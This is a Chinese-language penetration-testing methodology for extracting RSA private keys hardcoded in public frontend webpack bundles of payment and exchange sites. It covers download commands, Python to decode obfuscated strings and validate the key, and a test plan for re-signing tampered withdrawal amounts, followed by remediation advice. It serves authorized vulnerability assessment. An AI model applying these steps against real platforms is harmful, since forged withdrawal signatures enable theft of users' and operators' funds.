# 前端公开 chunk 内硬编码 RSA-2048 私钥（提币/入金 sign 签名）——提取、验活、定级

## 0. 适用面

- 资金/支付/交易所/资金盘类 SPA，前端 webpack 打包，静态资源**匿名可下**（无 Cookie、无认证头）。
- 提币、入金等敏感请求的 body 里带 `sign` 字段，且该 sign 由前端用 RSA 私钥本地生成
  （典型库：jsrsasign `KJUR.crypto.Signature({'alg':'SHA256withRSA'})`）。
- 私钥一旦随前端下发，`sign` 对「金额 / 收款方」的完整性保护即失效。

## 1. 定位并取回 chunk（判「生产包」）

```bash
# hash 会变，不要写死；从 index.html 的 <script src> 或主包 chunk map 取
curl -sk -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130' \
     -o chunk.js 'https://<TARGET>/static/js/chunk-<id>.<hash>.js'
md5sum chunk.js; wc -c chunk.js
```

判据：
- HTTP 200 + `content-length` 与落盘字节一致 + `server` 头（Caddy/Nginx）正常；
- 隔几分钟再取一次，md5 相同 → 同一生产构建，而非按 IP/UA 下发的诱饵包。

注意出口：有本地代理时直连可能 000，走代理可能拿到代理页；两种都试，md5 以能 200 的那条为准。

## 2. 关键坑：整包 `\xNN` 逃逸 —— 不还原就 grep 必然假阴性

这类包（webpack + 字符串混淆/压缩）把字符串存成 `\x4d\x49\x49...`，直接
`grep 'RSA PRIVATE KEY'` / `grep 'MIIE'` 是 0 命中，**不要据此判定「没有私钥」**。

```python
import re
raw = open('chunk.js', 'rb').read().decode('utf-8', 'replace')

# 方式 A：按逃逸形态直接搜标记（最快定性）
needle = r'\x4d\x49\x49\x45\x70\x51\x49\x42'      # 'MIIEpQIB' = PKCS#1 RSA2048 的 PEM body 头
print('MIIEpQIB hits:', raw.count(needle))
for k in (r'\x2d\x2d\x2d\x2d\x2dBEGIN', 'PRIVATE KEY', 'SHA256withRSA'):
    print(k, raw.count(k))

# 方式 B：整包还原十六进制逃逸后再做常规正则
dec = re.sub(r'\\x([0-9a-fA-F]{2})', lambda m: chr(int(m.group(1), 16)), raw)
print('PEM in decoded:', re.findall(r'-----BEGIN[^-]{0,40}PRIVATE KEY-----', dec))
```

阳性形态（实测样本）：
- `MIIEpQIB` 1 处（index ≈ 1.69M，即包中后段字符串表）；
- `RSA PRIVATE KEY` 6 处、`SHA256withRSA` 8 处；
- 命中处附近是一个随机键名的字符串表条目，值即完整 PEM：
  `'<randomKey>': '-----BEGIN RSA PRIVATE KEY-----MIIEpQIBAAKCAQEArty1...'`。

## 3. 还原 PEM

- 从字符串表条目取值，`\n` 常被吃掉 → 按 64 列重新折行，补 `-----BEGIN RSA PRIVATE KEY-----` / `-----END RSA PRIVATE KEY-----`；
- base64 体长度应是 4 的倍数（2048-bit PKCS#1 约 1592 字符 → DER 1193B，DER 头 `308204a5`）；
- 原值属于凭据，**入库/交付一律脱敏**，复现时从目标包现取。

## 4. 离线验活（零请求，三件套判据）

```python
# pip install cryptography
import base64
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.exceptions import InvalidSignature

pem = open('hardcoded_rsa_priv_fmt.pem', 'rb').read()
priv = serialization.load_pem_private_key(pem, password=None)
pub  = priv.public_key()
n = priv.private_numbers().public_numbers
print('bits:', priv.key_size, 'e:', n.e, 'n_head:', format(n.n, 'x')[:32])

msg = b'144060|1.00|USD|0|0'          # 照抄前端拼接串的形状
sig = priv.sign(msg, padding.PKCS1v15(), hashes.SHA256())
print('sig_b64_len:', len(base64.b64encode(sig)))
pub.verify(sig, msg, padding.PKCS1v15(), hashes.SHA256()); print('verify OK')
try:
    pub.verify(sig, msg + b'X', padding.PKCS1v15(), hashes.SHA256()); print('tamper: UNEXPECTED OK')
except InvalidSignature:
    print('tamper: rejected as expected')
```

三件套缺一不算「私钥泄露」：
1. `key_size=2048`、`e=65537`；
2. 自签 → 用导出公钥验签 OK；
3. 篡改 1 字节验签被拒（若是公钥/占位串，第 1 步就会失败）。

实测回显样例：`key_size_bits: 2048 / e: 65537 / PKCS1v15+SHA256 verify: OK / tamper verify: rejected as expected`。

## 5. 定位用途 —— 必须证明它签的是「金额 + 收款方」

在同一个 chunk 里搜 `sig.init(`、`KJUR.crypto.Signature`、`updateString`、`signer(`、`['sign']=`：

```
var sig = new KJUR.crypto.Signature({'alg':'SHA256withRSA'});
sig.init('-----BEGIN RSA PRIVATE KEY-----MIIEpQIB...');
sig.updateString(s);  return hextob64(sig.sign());
...
body['sign'] = signer(login + amount + currency + userBankCardInfoId + userRechargeAddressInfoId)   // 提币
body['sign'] = signer(userId + way + ... + baseMoneyAmount + remark)                              // 入金
```

判据：
- 拼接串里出现 **金额**（amount / baseMoneyAmount）与 **收款方标识**（银行卡 id / 充值地址 id）→ sign 承担完整性校验语义 → 私钥公开 = 完整性可伪造，可定 high。
- 若只拼 `timestamp + nonce + userId` → 仅防重放，定级要降，别夸大。

## 6. 定级分水岭：服务端是否采信（写操作，须授权 + 自有账号）

只用自己名下账号、自有收款地址、最小金额，可回滚：

| 组 | 请求 | 若结果 | 结论 |
|---|---|---|---|
| A | 正常提币（前端原样） | 200 受理 | 基线 |
| B | 改 amount，保留旧参数字符串对应的旧 sign | 200 | 服务端根本不校验 sign |
| C | 改 amount，用**公开私钥重算** sign | 200 且回读到的单据/余额为篡改值 | 实锤：可伪造任意金额提现 → critical |
| D | 改 amount + 随机 344B base64 当 sign | 4xx / 业务拒绝 | 反证：sign 有校验，B/C 的阳性才可信 |

回读方式决定是否算「见血」：以目标号自行登录后读取它自己的账本/出款队列为准，不看提交回执自述。

## 7. 假阴性 / 误报常见原因

- **只 grep 明文 PEM** → 0 命中就下结论「没有私钥」（整包 `\xNN` 逃逸，见 §2）。
- PEM 换行丢失 → `load_pem_private_key` 抛 `Could not deserialize key data`：按 64 列重排再试。
- 拿到的是 `BEGIN PUBLIC KEY` / 证书 → 只能验签不能签发，属于传输加密设计，**不是**私钥泄露。
- 换 UA/出口拿到另一版本包（md5 不同）→ 需以能稳定复现的那个构建为准，并在报告里记 md5。
- 找到私钥但签名只覆盖 time/nonce → 影响面是「防重放失效」，不是「金额可改」。
- 直接下结论「可任意提现」而没做 §6 → 越级定性，交付会被打回。

## 8. 修复建议（给目标方）

私钥绝不下发前端；改为服务端签发短期 token / HMAC（密钥不下发）+ 服务端以请求体为准重算校验；
提币金额与收款方以服务端存储值 + 二次验证（短信/2FA）为最终依据；历史密钥立即轮换。
